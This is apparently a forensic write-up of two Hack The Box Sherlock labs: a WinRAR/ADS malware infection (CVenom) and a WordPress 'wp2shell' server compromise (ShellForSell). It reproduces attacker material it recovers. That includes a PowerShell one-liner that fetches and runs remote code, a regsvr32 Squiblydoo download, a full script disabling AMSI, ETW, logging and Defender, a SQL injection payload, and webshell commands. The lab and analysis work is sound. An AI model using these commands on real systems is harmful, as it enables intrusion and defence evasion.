> - Link write-up #1: https://hackmd.io/@bMGaKJbHSWqauGaKAUyYhA/H1k5dNYpge
> - Link write-up HTB #2.1: https://hackmd.io/@bMGaKJbHSWqauGaKAUyYhA/r1fD-H4FGe
> - Link write-up HTB #2.2: https://hackmd.io/@KanroRikaKemem/r1fD-H4FGe

### XIX. CVenom:
> - Link lab: https://app.hackthebox.com/sherlocks/CVenom
> - Đề bài:
> ![image](https://hackmd.io/_uploads/SyN6cohRMe.png)

#### 1. Identify the malicious file used as the initial infection vector. Provide its full path.
We have `CVs` folder in `Desktop` of `someone` user:
![image](https://hackmd.io/_uploads/Hy57iA60Ge.png)
Using Virus Total to check all of them, and they are clean. I also checked `History` database of Edge, but I didn't find anything here .-. But when checking for `Ayoub_Hedri.rar` on VirusTotal:
![image](https://hackmd.io/_uploads/ryyjdpWkml.png)
This `.rar` file is malicious.

**Answer:** `C:\Users\someone\Desktop\CVs\Ayoub_Hedri.rar`

#### 2. The attacker combined path traversal with a technique to hide a malicious file inside the initially delivered file's structure. What is this Windows file system feature called?
Check for this `.rar` file in `7z`:
![image](https://hackmd.io/_uploads/SyrpiTb1mg.png)
This path traversal accesses to `ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\EdgeUpdate.lnk`. I found this web about traversal path attack in WinRAR:
![image](https://hackmd.io/_uploads/rJw3ZAZy7l.png)
It is CVE-2025-8088. If WinRAR version is before 7.13, it will be suffered by this security vulnerablility.
![image](https://hackmd.io/_uploads/S1vGMCZJ7x.png)
According to [this web](https://viettelsecurity.com/vi/lo-hong-trong-winrar/), this vulnerabliity allows files that have special structure access to the system. It will write `.lnk` or `.exe`, then these file will be set off if we press some particular key compinations or, in this situation, it starts whenever the system reboots because of being written in `Startup` folder. Check this .`rar` file in [010 Editor](https://www.sweetscape.com/download/010editor/download_010editor_win64.html):
![image](https://hackmd.io/_uploads/rkJ7cCZJQe.png)
The technique used in this attack is NTFS streams service, in other words, it is Alternate Data Streams or ADS. The full name of a NTFS stream is of the form below.
```
<filename>:<stream name>:<stream type>
```
All files on an NTFS volume consist of at least one stream - the main stream. Users, however, can:
- Adding data to a file without changing its original view.
- Hiding data in a way that is "invisible" to the average user.

**Answer:** `Alternate Data Streams`

#### 3. What is the name and version of the vulnerable application that was used by the victim and facilitated the initial access entry point for the attacker?
Using Registry Explorer to check the version of `WinRAR.exe` in `SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall`:
![image](https://hackmd.io/_uploads/Hk0pPJMJQe.png)

**Answer:** `WinRAR 7.11`

#### 4. What is the CVE identifier for the vulnerability exploited?
According to the information founded in task 2, the answer is `CVE-2025-8088`.

**Answer:** `CVE-2025-8088`

#### 5. What is the full path, including the filename, of the malicious file dropped for persistence?
According to the information founded in task 2 and `$MFT`:
![image](https://hackmd.io/_uploads/S1fRKkzJQl.png)

**Answer:** `C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\EdgeUpdate.lnk`

#### 6. What is the full path of the legitimate application whose component the malicious file was masquerading as?
In AmCache, I found these components:
![image](https://hackmd.io/_uploads/H1D48mmyQg.png)
I tried to fill the two answers but both of them are wrong:
![image](https://hackmd.io/_uploads/B1OBLXmy7x.png)
![image](https://hackmd.io/_uploads/ryut8X71Qg.png)
Recheck the content of question, I need to find an application, not its component. `MicrosoftEdgeUpdate.exe` is just the component of `msedge.exe`.
![image](https://hackmd.io/_uploads/Sy56UX7kQe.png)

**Answer:** `C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe`

#### 7. The malicious persistence file facilitates post-exploitation. What is the XOR key value used during the execution of a script that provides the attacker with remote execution while evading defenses on the endpoint?
Because `.lnk` was deleted, I will unrar the malicious `.rar` to find this `.lnk`:
![image](https://hackmd.io/_uploads/S10yhQm17e.png)
We have `fix.py` here:
``` py
import struct
import zlib

src = r"C:\Users\Ha Nguyen\Desktop\CTF\CVenom\Work\Ayoub_Hedri.rar"
dst = r"C:\Users\Ha Nguyen\Desktop\CTF\CVenom\Work\stm_fixed.rar"

data = bytearray(open(src, "rb").read())
crc_off = 0x77D
body_off = 0x781
body_len = 2 + 157
type_off = 0x783
orig = struct.unpack("<I", data[crc_off:crc_off + 4])[0]
calc = zlib.crc32(bytes(data[body_off:body_off + body_len])) & 0xFFFFFFFF
print(hex(orig), hex(calc))
assert orig == calc
assert data[type_off] == 3
data[type_off] = 2
new_crc = zlib.crc32(bytes(data[body_off:body_off + body_len])) & 0xFFFFFFFF
data[crc_off:crc_off + 4] = struct.pack("<I", new_crc)
open(dst, "wb").write(data)
print(hex(new_crc))
```
![image](https://hackmd.io/_uploads/rJJrhmQJQe.png)
The above script edits the copy version of `Ayoub_Hedri.rar` so that `7z.exe` can read the ADS payload. Because `Block[2]` is a service header (`HeadType = 3`), this block are not show in 7z so that we only see `.pdf` file. This script changes `HeadType` to `2` (normal file header), then 7z can treat this block like a normal file, and we can extract this block. Check for its information:
![image](https://hackmd.io/_uploads/SkjwnQ717e.png)
Then extract it:
![image](https://hackmd.io/_uploads/SyD337XkXx.png)
![image](https://hackmd.io/_uploads/rkvNRmX17g.png)
Using DIE to check this `.bin` file:
![image](https://hackmd.io/_uploads/HJ96UEmkme.png)
It's our `.lnk` that we're finding. Using `LECmd.exe` to analyse this file:
![image](https://hackmd.io/_uploads/HJPg_NQyQx.png)
The above script accesses `PowerShell.exe`, then uses base64 combined with the key is `$k=90` (`0x5A` in hex).

**Answer:** `0x5A`

#### 8. What is the full remote URL of the script executed to bypass and disable defenses?
Using the following script to decode the payload:
``` py
import base64
e = "Ex8CchMIF3p9Mi4uKilgdXUoOy10PTMuMi84Lyk/KDk1NC4/NC50OTU3dSk0andqLSMjdR0/LikvPTsOPzQpMjV1NzszNHUpOyM1NDsoO3QqKWt9c2EJLjsoLncJNj8/Knp3KXpvYSg/PSksKGloenUpenU0enUvenUzYDIuLipgdXVrbWhrb2JrbGhtdS8qPjsuP3QpOS56KTkoNTgwdD42Ng=="
print("".join(chr(b ^ 90) for b in base64.b64decode(e)))
```
We get this result:
``` powershell
IEX(IRM 'https://raw.githubusercontent.com/sn0-0wyy/GetsugaTensho/main/sayonara.ps1');Start-Sleep -s 5;regsvr32 /s /n /u /i:http://1721581627/update.sct scrobj.dll
```
The above script downloads `sayonara.ps1`, 5s after that, [Squiblydoo](https://socprime.com/blog/squiblydoo-attack-analysis-detection-and-mitigation/) technique is used to downloads `http://1721581627/update.sct` by using `regsvr32.exe` and executes the downloaded file, with the support of `scrobj.dll`.
![image](https://hackmd.io/_uploads/S1_g-fPyXx.png)

**Answer:** `https://raw.githubusercontent.com/sn0-0wyy/GetsugaTensho/main/sayonara.ps1`

#### 9. When did the defense evasion script ran to suppress security features on the endpoint?
We have the following information:
![image](https://hackmd.io/_uploads/HyMnZGDyme.png)
In `winevt\Logs\Microsoft-Windows-PowerShell%4Operational.evtx`, I found this script:
![image](https://hackmd.io/_uploads/Sy0NSMvkXe.png)
Its readable version:
``` powershell
Set-PSReadLineOption -HistorySaveStyle SaveNothing
$1q2uzx = [Ref]
$amsiUtils = $1q2uzx.Assembly.GetType("System.Management.Automation.AmsiUtils")
$amsiInitFailed = $amsiUtils.GetField("amsiInitFailed", "NonPublic,Static")
$amsiInitFailed.SetValue($null, $true)
$systemCore = [Reflection.Assembly]::LoadWithPartialName("System.Core")
$eventProviderType = $systemCore.GetType("System.Diagnostics.Eventing.EventProvider")
$mEnabledField = $eventProviderType.GetField("m_enabled", "NonPublic,Instance")
$psEtwLogProviderType = [Ref].Assembly.GetType("System.Management.Automation.Tracing.PSEtwLogProvider")
$etwProviderField = $psEtwLogProviderType.GetField("etwProvider", "NonPublic,Static")
$etwProviderInstance = $etwProviderField.GetValue($null)
$mEnabledField.SetValue($etwProviderInstance, 0)
New-Item -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" -Force
New-Item -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging" -Force
Set-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" -Name "EnableScriptBlockLogging" -Value 0 -Force
Set-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging" -Name "EnableModuleLogging" -Value 0 -Force
$null = reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" /v EnableLUA /t REG_DWORD /d 0 /f 2>$null
Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue
Set-MpPreference -DisableIOAVProtection $true -ErrorAction SilentlyContinue
Set-MpPreference -DisableBehaviorMonitoring $true -ErrorAction SilentlyContinue
Set-MpPreference -DisableBlockAtFirstSeen $true -ErrorAction SilentlyContinue
Set-MpPreference -DisableEmailScanning $true -ErrorAction SilentlyContinue
Set-MpPreference -DisableScriptScanning $true -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionPath $env:TEMP -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionPath "$env:USERPROFILE\AppData\LocalLow\Microsoft\CryptnetUrlCache" -ErrorAction SilentlyContinue
```
It deletes commands in `ConsoleHost_history.txt`, disables AMSI (Antimalware Scan Interface), ETW (Event Tracing for Windows), UAC (User Account Control) and Windows Defender, and enable logging function of Script Block and Module. Check the Details tab of this event to find the execute timestamp:
![image](https://hackmd.io/_uploads/H1SsdfPJXe.png)

**Answer:** `2026-08-14 10:19:11`

#### 10. The script execution downloads an unconventional file to facilitate remote execution for the attacker. What is the remote IP address from where it is downloaded?
We have this URL: `http://1721581627/update.sct`. Convert `1721581627` from dec to IP:
![image](https://hackmd.io/_uploads/SkRQKzwyXe.png)

**Answer:** `102.157.64.59`

#### 11. What is the name of the technique the attacker used in the previous question?
According to task 8, this attack technique is `Squiblydoo`.

**Answer:** `Squiblydoo`

#### 12. During the final stage of the attack, the unconventional file drops a PE payload onto the system to establish remote shell access. What is the full remote URL from where the payload was fetched?
In the script in task 9, there is a exclusive path:
![image](https://hackmd.io/_uploads/H12PRGDy7x.png)
![image](https://hackmd.io/_uploads/rkr5CMwyQx.png)
`CryptnetUrlCache` folder is a part of the Internet Cache, it is created when visiting a website, then the next time visiting that website, the resources in that folder are loaded in the browser, and only the changes to the web page since the last visiting of the page are downloaded from the Internet, that makes it seem like the web page is loading faster. The contents of the folder are created by the Cryptographic Services. These are accessed by the Cryptography API. Using [`cryptnet-dump`](https://github.com/truekonrads/ocspcryptneturlcache) to analyse this folder:
![image](https://hackmd.io/_uploads/S1ADDu_kQx.png)
![image](https://hackmd.io/_uploads/BkCnD__1Xg.png)
In the above table, there is an URL containing `102.157.64.59`. Display its full path:
![image](https://hackmd.io/_uploads/HyQPY_dkQg.png)
Its data is in `C\\Users\\someone\\AppData\\LocalLow\\Microsoft\\CryptnetUrlCache\\Content\\71344B6AF035A29EF8737533CE450492`.

**Answer:** `http://102.157.64.59/msgedgeupdate.dll`

#### 13. What is the SHA-256 hash of the C2 payload?
Check the SHA256 hash of `CryptnetUrlCache\\Content\\71344B6AF035A29EF8737533CE450492`:
![image](https://hackmd.io/_uploads/SyRN9dOJXg.png)

**Answer:** `df881a2b494660ed5051806eab733ab564e3ec26c3cf42272d728bf1906d8c19`

#### 14. During the final stage, the C2 payload decrypts obfuscated shellcode. What is the XOR key used in the shellcode decryption?
Check for the program language of this `.dll` file by using DIE:
![image](https://hackmd.io/_uploads/S12XyFdymx.png)
Using [`upx`](https://github.com/upx/upx) to remove packaging layers, then using IDA to analyse the new file:
![image](https://hackmd.io/_uploads/By1isKd1ml.png)
In `Start` function, beside `xor reg reg`, I found this instrution:
![image](https://hackmd.io/_uploads/S1yy0KuJ7l.png)
![image](https://hackmd.io/_uploads/SJ08At_y7g.png)
- `VirtualAlloc(0, 0x200, 0x3000, 0x40)` allocates 512 bytes for `PAGE_EXECUTE_READWRITE` (`0x3000 = MEM_COMMIT | MEM_RESERVE, 0x40 = RWX`).
- The first lap copies 128 DWORDs (128×4 = 512 bytes) from `unk_1F9FA4000` (encoded blob in `.dll`) to the allocated region.
- The second lap decodes each of DWORDs: `v0[i] = bswap32( ROR32(v0[i], 13) ^ 0xDEAD1899 )`. For each DWORD: Rotate right 13 bits $\rightarrow$ XOR with `0xDEAD1899` $\rightarrow$ Reverse byte order.
- `VirtualFree(v0, 0, 0x8000) (MEM_RELEASE)` is used to release memory region.

**Answer:** `0xDEAD1899`

#### 15. What is the full C2 address from where the attacker maintains their remote access?
In `Start()` function, go to `unk_1F9FA4000` in Hex View-1:
![image](https://hackmd.io/_uploads/SJxUp0YkXg.png)
Export 512 bytes of this memory region by using Shift + E, then save as `blob.bin`:
![image](https://hackmd.io/_uploads/BkPICAYymg.png)
![image](https://hackmd.io/_uploads/SJYd2AFkXl.png)
![image](https://hackmd.io/_uploads/SJqORCYkQg.png)
Using the following script to get the before-XOR-data `shellcode.bin`:
``` py
import struct
import sys

KEY = 0xDEAD1899
M = 0xFFFFFFFF
def ror(x, n): return ((x >> n) | (x << (32 - n))) & M
def bswap(x): return struct.unpack("<I", struct.pack(">I", x))[0]
def decrypt(data):
    out = bytearray()
    for i in range(0, len(data), 4):
        d = struct.unpack("<I", data[i:i + 4])[0]
        out += struct.pack("<I", bswap(ror(d, 13) ^ KEY))
    return bytes(out)
raw = open(sys.argv[1], "rb").read()[:512]
open(sys.argv[2], "wb").write(decrypt(raw))
```
![image](https://hackmd.io/_uploads/HJRTZkcJ7g.png)
Using IDA to analyse `shellcode.bin`:
![image](https://hackmd.io/_uploads/H1oSe-jJQx.png)
`v11 = 0x3B409D66C4760002LL;` is `sockaddr_in` structure, it contains the information of C2 Server. Little-Endian is used to save this variable, so the byte order is `02 00 | 76 C4 | 66 9D 40 3B`:
- `02 00`: `AF_INET`
- `76 C4`: Port `0x76C4 = 30404`
- `66 9D 40 3B`: `102.157.64.59`

**Answer:** `102.157.64.59:30404`

#### 16. After establishing a C2 connection, the payload is deleted as part of the attack's cleanup. How long (in seconds) was the C2 payload active before it was deleted?
In `$MFT`, I found a deleted `msedgeupdate.dll` file in `C:\Users\someone\AppData\Local\Temp`:
![image](https://hackmd.io/_uploads/ryCcvbiJQx.png)
Its creating timestamp is `2026-08-14 15:19:23`. Now I will analyse `$J` file:
> `$J` is a part of `$USNJrnl` metadata file. `$J` stores the information of files-changing (modify, remove,...). We can combine `$MFT` and `$J` to have the more detail artifacts.

![image](https://hackmd.io/_uploads/Bkl3YbjkXx.png)
Using `TimelineExplorer.exe` to find the timestamp:
![image](https://hackmd.io/_uploads/B1-5pbj1ml.png)
The file was deleted at `15:28:20`, or 537s after file-creating.

**Answer:** `537`

### XX. ShellForSell:
> - **Link lab:** https://app.hackthebox.com/sherlocks/ShellForSell
> - **Đề bài:** A recently deployed internal server is believed to have been compromised. The server serves multiple purposes internally at Alliance Systems; thus, it is critical to understand the extent of the incident. A triage image from the UAC tool has been provided. However, the incident is believed to have occurred at least a day before the incident team was informed, so live artifacts may not be of much help.

#### 1. When did the attacker start the enumeration of the server?
Using FTK Imager to analyse this challenge. In `/var/log/apache2/access.log.1`, there are so much request, whose status code is `404`, were sent to find if there is any `config.php` in the system:
![image](https://hackmd.io/_uploads/BJKJ8D2Jme.png)
This attack comes from an internal IP (`192.168.72.131`). At `2026/07/31 09:10:04`, the status code is `200`.
![image](https://hackmd.io/_uploads/SysewPnkXe.png)
Attacker started the enumeration of the server at `[31/Jul/2026:09:09:22 +0000]`:
![image](https://hackmd.io/_uploads/HJb6oD2y7e.png)

**Answer:** `2026-07-31 09:09:22`

#### 2. The attacker performed a credential-stuffing attack. How many total attempts were made in total?
There was 45 attempt that attacker login to `login.php`:
![image](https://hackmd.io/_uploads/rkHt3v3kQg.png)

**Answer:** `45`

#### 3. Which CVEs did the attacker chain together to gain command execution on the server?
I found a lot of `wp2shell` keywords:
![image](https://hackmd.io/_uploads/HkXE6wh1Xe.png)
Search on Google:
![image](https://hackmd.io/_uploads/SyOBpv3Jmg.png)
This vulnerability comes from batch-route confusion in REST API of WordPress, and it relates to CVE-2026-63030 and CVE-2026-60137. The mechanism of `wp2shell` bases on the improper interaction between requests in REST API of WordPress. When batch requests are handled, there is a logic error which allowing attackers inject malicious instrutions, then it causes SQLi and RCE attack.

**Answer:** `CVE-2026-60137, CVE-2026-63030`

#### 4. When was the vulnerability exploited?
In task 3, we found that this vulnerability was exploited at `[31/Jul/2026:09:15:14 +0000]`.

**Answer:** `2026-07-31 09:15:14`

#### 5. The exploit specifically adds spoofed timestamps during its exploitation of the backend. What is the spoofed timestamp value?
At 9h9', attacker accessed to a lot of files in `/wp-content/`:
![image](https://hackmd.io/_uploads/ryrybj6k7e.png)
Go to `/var/www/html/wordpress/wp-content/`, there is only `debug.log` here:
![image](https://hackmd.io/_uploads/HkNw-jTJXl.png)
I found the following SQL query:
``` sql
LIMIT 0, 500' at line 4 for query SELECT SQL_CALC_FOUND_ROWS  wp_posts.*
					 FROM wp_posts 
					 WHERE 1=1  AND wp_posts.post_author NOT IN (1) AND 1=0 UNION ALL SELECT 0,1,0x323032302d30312d30312030303a30303a3030,0x323032302d30312d30312030303a30303a3030,0x5b656d6265642077696474683d2235303022206865696768743d22373530225d687474703a2f2f3139322e3136382e37322e3136342f323032362f30362f30332f68656c6c6f2d776f726c642f23393334306237626263363936315b2f656d6265645d,0x74726967676572,'',0x7075626c697368,0x636c6f736564,0x636c6f736564,'',0x74726967676572,'','',0x323032302d30312d30312030303a30303a3030,0x323032302d30312d30312030303a30303a3030,'',0,'',0,0x706f7374,'',0 UNION ALL SELECT 11,1,0x323032302d30312d30312030303a30303a3030,0x323032302d30312d30312030303a30303a3030,0x7b226e61765f6d656e755f6974656d5b313834333536333136315d223a7b2274797065223a226e61765f6d656e755f6974656d222c22757365725f6964223a312c2276616c7565223a7b226f626a6563745f6964223a302c226f626a656374223a22222c226d656e755f6974656d5f706172656e74223a302c22706f736974696f6e223a302c2274797065223a22637573746f6d222c227469746c65223a2267656e657261746564222c2275726c223a2268747470733a2f2f6578616d706c652e696e76616c69642f222c22746172676574223a22222c22617474725f7469746c65223a22222c226465736372697074696f6e223a22222c22636c6173736573223a22222c2278666e223a22222c22737461747573223a227075626c697368222c226e61765f6d656e755f7465726d5f6964223a302c225f696e76616c6964223a66616c73657d7d7d,0x6368616e6765736574,'',0x667574757265,0x636c6f736564,0x636c6f736564,'',0x65633239616635392d643865302d346331322d393235342d313137653635663162356466,'','',0x323032302d30312d30312030303a30303a3030,0x323032302d30312d30312030303a30303a3030,'',1843563160,'',0,0x637573746f6d697a655f6368616e6765736574,'',0 UNION ALL SELECT 1843563160,1,0x323032302d30312d30312030303a30303a3030,0x323032302d30312d30312030303a30303a3030,0x6f75746572,0x6f75746572,'',0x6472616674,0x636c6f736564,0x636c6f736564,'',0x6f75746572,'','',0x323032302d30312d30312030303a30303a3030,0x323032302d30312d30312030303a30303a3030,'',11,'',0,0x706f7374,'',0 UNION ALL SELECT 12,1,0x323032302d30312d30312030303a30303a3030,0x323032302d30312d30312030303a30303a3030,'',0x6361636865,'',0x7075626c697368,0x636c6f736564,0x636c6f736564,'',0x6361636865,'','',0x323032302d30312d30312030303a30303a3030,0x323032302d30312d30312030303a30303a3030,'',11,'',0,0x706f7374,'',0 UNION ALL SELECT 1843563161,1,0x323032302d30312d30312030303a30303a3030,0x323032302d30312d30312030303a30303a3030,0x6e6176,0x6e6176,'',0x7075626c697368,0x636c6f736564,0x636c6f736564,'',0x6e6176,'','',0x323032302d30312d30312030303a30303a3030,0x323032302d30312d30312030303a30303a3030,'',13,'',0,0x6e61765f6d656e755f6974656d,'',0 UNION ALL SELECT 13,1,0x323032302d30312d30312030303a30303a3030,0x323032302d30312d30312030303a30303a3030,0x7061727365,0x7061727365,'',0x7061727365,0x636c6f736564,0x636c6f736564,'',0x7061727365,'','',0x323032302d30312d30312030303a30303a3030,0x323032302d30312d30312030303a30303a3030,'',1843563162,'',0,0x72657175657374,'',0 UNION ALL SELECT 1843563162,1,0x323032302d30312d30312030303a30303a3030,0x323032302d30312d30312030303a30303a3030,0x696e6e6572,0x696e6e6572,'',0x6472616674,0x636c6f736564,0x636c6f736564,'',0x696e6e6572,'','',0x323032302d30312d30312030303a30303a3030,0x323032302d30312d30312030303a30303a3030,'',13,'',0,0x706f7374,'',0 -- -)  AND ((wp_posts.post_type = 'post' AND (wp_posts.post_status = 'publish' 
OR wp_posts.post_status = 'private')))
```
The original query of WordPress is:
``` sql
SELECT SQL_CALC_FOUND_ROWS wp_posts.* FROM wp_posts WHERE 1=1 AND wp_posts.post_author NOT IN (1) AND ((wp_posts.post_type = 'post' AND (wp_posts.post_status = 'publish' OR wp_posts.post_status = 'private')))
```
According to [this link](https://stackoverflow.com/questions/40912008/retrieving-data-from-wp-posts-table-in-wordpress), we have the structure of `wp_posts` table:
![image](https://hackmd.io/_uploads/HJCWHjTk7e.png)
This table includes 23 rows. We have readable version of the SQL payload after using CyberChef to decode:
![image](https://hackmd.io/_uploads/r1Gdvjpy7e.png)
``` sql
SELECT SQL_CALC_FOUND_ROWS wp_posts.* FROM wp_posts
WHERE 1=1 AND wp_posts.post_author NOT IN (1) AND 1=0
UNION ALL SELECT
  0, 1, '2020-01-01 00:00:00', '2020-01-01 00:00:00',
  '[embed width="500" height="750"]http://192.168.72.164/2026/06/03/hello-world/#9340b7bbc6961[/embed]',
  'trigger', '', 'publish', 'closed', 'closed', '', 'trigger', '', '',
  '2020-01-01 00:00:00', '2020-01-01 00:00:00', '', 0, '', 0, 'post', '', 0
UNION ALL SELECT
  11, 1, '2020-01-01 00:00:00', '2020-01-01 00:00:00',
  '{"nav_menu_item[1843563161]":{"type":"nav_menu_item","user_id":1,"value":{"object_id":0,"object":"","menu_item_parent":0,"position":0,"type":"custom","title":"generated","url":"https://example.invalid/","target":"","attr_title":"","description":"","classes":"","xfn":"","status":"publish","nav_menu_term_id":0,"_invalid":false}}}',
  'changeset', '', 'future', 'closed', 'closed', '', 'ec29af59-d8e0-4c12-9254-117e65f1b5df', '', '',
  '2020-01-01 00:00:00', '2020-01-01 00:00:00', '', 1843563160, '', 0, 'customize_changeset', '', 0
UNION ALL SELECT
  1843563160, 1, '2020-01-01 00:00:00', '2020-01-01 00:00:00',
  'outer', 'outer', '', 'draft', 'closed', 'closed', '', 'outer', '', '',
  '2020-01-01 00:00:00', '2020-01-01 00:00:00', '', 11, '', 0, 'post', '', 0
UNION ALL SELECT
  12, 1, '2020-01-01 00:00:00', '2020-01-01 00:00:00',
  '', 'cache', '', 'publish', 'closed', 'closed', '', 'cache', '', '',
  '2020-01-01 00:00:00', '2020-01-01 00:00:00', '', 11, '', 0, 'post', '', 0
UNION ALL SELECT
  1843563161, 1, '2020-01-01 00:00:00', '2020-01-01 00:00:00',
  'nav', 'nav', '', 'publish', 'closed', 'closed', '', 'nav', '', '',
  '2020-01-01 00:00:00', '2020-01-01 00:00:00', '', 13, '', 0, 'nav_menu_item', '', 0
UNION ALL SELECT
  13, 1, '2020-01-01 00:00:00', '2020-01-01 00:00:00',
  'parse', 'parse', '', 'parse', 'closed', 'closed', '', 'parse', '', '',
  '2020-01-01 00:00:00', '2020-01-01 00:00:00', '', 1843563162, '', 0, 'request', '', 0
UNION ALL SELECT
  1843563162, 1, '2020-01-01 00:00:00', '2020-01-01 00:00:00',
  'inner', 'inner', '', 'draft', 'closed', 'closed', '', 'inner', '', '',
  '2020-01-01 00:00:00', '2020-01-01 00:00:00', '', 13, '', 0, 'post', '', 0
-- -) AND ((wp_posts.post_type = 'post' AND (wp_posts.post_status = 'publish' OR wp_posts.post_status = 'private')))
```
The fake timestamp is `2020-01-01 00:00:00`. Attacker took advantage of an error plugin in order to force WordPress to return fake `wp_posts`. Then, this payload downloaded data from `192.168.72.164`, and spoofed an object to RCE. After this stage, `POST /wp-login.php` returned `302` status code, `plugin-install.php?tab=upload`, and `update.php?action=upload-plugin`, this means attacker have permissions of admin.

**Answer:** `2020-01-01 00:00:00`

#### 6. When did the attacker first gain OS-level RCE capability via the exploit?
In `/var/log/apache2/access.log.1`:
![image](https://hackmd.io/_uploads/H1W3iipkXx.png)
At `[31/Jul/2026:09:16:08 +0000]`, attacker using `c=` (`command`) to run the first command.

**Answer:** `2026-07-31 09:16:08`

#### 7. What is the full filesystem path of the web shell primarily used by the attacker?
There are two filesystems of the web shell here:
![image](https://hackmd.io/_uploads/BJ406oa1Xx.png)
`/wp-content/plugins/wp2shell_3bc0ab20/wp2shell_3bc0ab20.php`, and
![image](https://hackmd.io/_uploads/HJFeAopJXx.png)
`/wp-content/plugins/wp2shell_767ea7d9/wp2shell_767ea7d9.php`. As we can see, the second file was used a lot.

**Answer:** `/var/www/html/wordpress/wp-content/plugins/wp2shell_767ea7d9/wp2shell_767ea7d9.php`

#### 8. When did the attacker successfully log in to the machine with a privileged account due to password reuse across the blog and system login?
In previous task, we know that attacker can read `etc/passwd`, `ps aux` at `09:17`-`09:18`, then they use the password to login to the machine. Check for `/var/log/auth.log`:
![image](https://hackmd.io/_uploads/Hkg6uHAJXe.png)
The login session of `192.168.72.131` was accepted.

**Answer:** `2026-07-31 09:23:10`

#### 9. What is the full path of the file that the attacker added for persistence?
Export `bodyfile.txt` by timestamp:
![image](https://hackmd.io/_uploads/ByhH0BRJmg.png)
``` ubuntu
mactime -b bodyfile/bodyfile.txt -d -y -z UTC 2026-07-31..2026-08-02 > timeline.csv
```
Using `TimelineExplorer.exe` to analyse `timeline.csv`. At the timestamp after `09:23:10`:
![image](https://hackmd.io/_uploads/HyN60SRkme.png)
As we can see, attacker accessed to `/root/.ssh/authorized_keys`, then modified it.
> `/root/.ssh/authorized_keys` contains list of public keys allowing to login to `root` account through SSH without using password.

**Answer:** `/root/.ssh/authorized_keys`

#### 10. What is the full path of the file that gave the attacker database credential access?
At the end of `root/.bash_history` file:
![image](https://hackmd.io/_uploads/HJpmFgJl7x.png)
According to [this link](https://www.wpbeginner.com/beginners-guide/how-to-edit-wp-config-php-file-in-wordpress/), `wp-config.php` is an important part of every self-hosted WordPress site. It holds important settings that help WordPress connect to the database and run smoothly. Along with database details, this file can also include settings for debugging, security keys, memory limits, and more. [This link](https://github.com/WordPress/WordPress/blob/master/wp-config-sample.php) contains default content of a `wp-config.php`.

**Answer:** `/var/www/html/wordpress/wp-config.php`

#### 11. What is the full command that the attacker used to dump every database on the server?
In the previous task, we can see that attacker used a command to dump all the database with the permission of `wpuser`, after that, they connected with the permission of `root` user.

**Answer:** `mysqldump -u root -p --all-databases > config.sql`

#### 12. When was the database successfully dumped?
In `/var/log/auth.log`, the SSH session was open from `09:23:10` to `09:33:47`, meaning that this is the period during which the database successfully dumped:
![image](https://hackmd.io/_uploads/HydN4skxQg.png)
In `09:27:23` and `09:28:40`, the `config.sql` file was created and modified respectively.
![image](https://hackmd.io/_uploads/SJ97Ss1lml.png)

**Answer:** `2026-07-31 09:27:23`

#### 13. What is the name of the WordPress administrator user that was created by exploiting the vulnerability to upload the web shell and used for the majority of their operation?
In `access.log`, with `wp2shell_3bc0ab20` webshell, we have deleted user:
![image](https://hackmd.io/_uploads/Byg-woJeXe.png)
All of commands that this webshell run:
``` bash
# 09:16:08 UTC
id
# 09:16:08 UTC (tham số delete_user=wp2_9340b7bbc696&reassign=1, không phải lệnh shell)
# 09:16:08 UTC
d=$(pwd); case "$d" in */wp-content/plugins/*) cd / && rm -rf "$d";; esac
```
Similar to `wp2shell_767ea7d9` webshell, the deleted user is `wp2_758d54eed8a9`:
![image](https://hackmd.io/_uploads/Sym7KskeXl.png)
``` bash
# 09:16:24 UTC
pwd
# 09:16:32 UTC
cd /var/www/html/wordpress/wp-content/plugins/wp2shell_767ea7d9 2>/dev/null; uname -a; printf '__wp2shellcwd__%s' "$(pwd)"
# 09:16:46 UTC
cd /var/www/html/wordpress/wp-content/plugins/wp2shell_767ea7d9 2>/dev/null; cd /; printf '__wp2shellcwd__%s' "$(pwd)"
# 09:16:49 UTC
cd / 2>/dev/null; ls -la; printf '__wp2shellcwd__%s' "$(pwd)"
# 09:17:26 UTC
cd / 2>/dev/null; cat /etc/passwd; printf '__wp2shellcwd__%s' "$(pwd)"
# 09:18:26 UTC
cd / 2>/dev/null; ps aux; printf '__wp2shellcwd__%s' "$(pwd)"
# 09:18:38 UTC delete_user=wp2_758d54eed8a9&reassign=1
# 09:18:38 UTC
d=$(pwd); case "$d" in */wp-content/plugins/*) cd / && rm -rf "$d";; esac
```

**Answer:** `wp2_758d54eed8a9`

#### 14. What is the username and hostname of the attacker's machine?
In `/root/.ssh/authorized_keys`:
```
